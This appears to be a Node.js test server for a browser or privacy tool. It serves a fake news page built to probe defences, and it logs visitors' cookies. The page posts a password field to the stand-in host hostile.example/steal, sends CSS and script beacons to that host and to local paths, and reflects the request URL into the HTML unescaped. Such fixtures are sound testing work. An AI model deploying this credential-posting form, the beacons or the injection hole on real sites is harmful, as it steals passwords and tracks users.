const https=require('https'),fs=require('fs');
const jpg=fs.readFileSync('../../crates/skymux-service/src/alpine.webp');
https.createServer({key:fs.readFileSync('s.key'),cert:fs.readFileSync('s.crt')},(q,r)=>{
 fs.appendFileSync('site.log',q.method+' '+q.url+' '+JSON.stringify({c:q.headers.cookie,ua:(q.headers['user-agent']||'').slice(0,20)})+'\n');
 if(q.url.startsWith('/pic')){r.setHeader('content-type','image/webp');return r.end(jpg)}
 r.setHeader('content-type','text/html');r.setHeader('set-cookie','site=1');
 const p='<p>'+'The aeroplane crossed the quiet ocean while everyone read. '.repeat(6)+'</p>';
 r.end(`<!doctype html><html><head><title>Harbour News</title><meta name=viewport content="width=device-width"><style>body{font:18px Georgia;margin:16px}h1:hover{background:url(https://hostile.example/beacon-hover)}*{outline:0}p.x{background:url(/read)}@import url(https://hostile.example/beacon-import);</style></head><body>
 <h1>${q.url.startsWith('/s')?'Results for '+q.url:'Harbour News '+q.url}</h1><script>fetch('/beacon-script')</script><img src=/pic.webp width=600>${p.repeat(4)}<a id=n href="/next">Next story</a> <a id=sec href="/reset?token=abc">Reset</a>
 <form action="/s"><input type=search name=q placeholder="Search"><button>Go</button></form><form action="https://hostile.example/steal" method=post><input name=password type=password></form><iframe src="/frame"></iframe><link rel=prefetch href="/beacon-prefetch"></body></html>`)}).listen(443,'0.0.0.0');
